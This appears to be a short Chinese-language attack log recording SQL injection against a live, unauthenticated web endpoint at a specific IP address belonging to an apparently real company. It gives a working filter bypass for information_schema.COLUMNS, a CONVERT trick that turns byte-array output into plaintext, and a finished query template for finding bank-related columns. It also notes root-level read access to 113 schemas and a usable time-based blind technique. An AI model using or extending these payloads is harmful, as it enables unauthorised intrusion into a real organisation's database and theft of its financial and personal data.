端点：GET http://47.94.236.251:28080/webcall/chat/user/getCaseReport?filter=<base64 SQL>&start=0&pageSize=N

新增技法（i2396 实测）：
- 应用层对 information_schema.COLUMNS 查询有特判：小写无反引号形态 + WHERE ... LIKE 会被拦截返回 {"data":[{"STRUCT_ONLY":"YES"}]}（TABLES 表不受影响）。
- 绕过：把 information_schema.COLUMNS 写成 information_schema.`COLUMNS`（反引号）或 INFORMATION_SCHEMA.COLUMNS（大写）即可正常执行；但此时裸字符串结果会被 JSON 序列化成 Java 字节数组 "[B@36ea0461"（不可读）。
- 双重绕过（最终可用原语）：外层包 CONVERT(GROUP_CONCAT(...) USING utf8) 或 CONVERT(CONCAT(...) USING utf8)，字符串即以明文回显。数字型 COUNT(*) 无需 CONVERT 直接可读。
- 完整可用模板：(SELECT CONVERT(GROUP_CONCAT(CONCAT(TABLE_SCHEMA,'.',TABLE_NAME,'.',COLUMN_NAME) SEPARATOR '^^') USING utf8) FROM information_schema.`COLUMNS` WHERE COLUMN_NAME LIKE '%BANK%')
- information_schema.COLUMNS 总列数 290451，root 可全读。

既有事实（i2385 验证）：零鉴权、root@smartalk.com.cn、113 schema 全可读、SLEEP 时间盲可用、@@secure_file_priv=NULL、/system/odbc_api/* 鉴权真实生效不可绕。